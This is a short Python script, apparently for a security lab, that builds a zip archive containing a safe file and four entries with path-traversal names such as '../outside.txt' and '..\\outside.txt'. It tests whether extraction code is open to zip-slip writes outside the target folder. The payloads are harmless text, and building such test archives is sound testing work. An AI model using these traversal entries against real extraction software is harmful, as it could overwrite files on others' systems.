import zipfile

ZIP_PATH = "lab_zip_slip_test.zip"

variants = [
    "../outside.txt",
    "..\\outside.txt",
    "../../../../outside.txt",
    ".././../outside.txt"
]

with zipfile.ZipFile(ZIP_PATH, "w") as zf:
    zf.writestr("safe_file.txt", "This file is safe.")
    for v in variants:
        zf.writestr(v, f"Payload test for {v}")

print(f"[+] ZIP test tạo xong: {ZIP_PATH}")
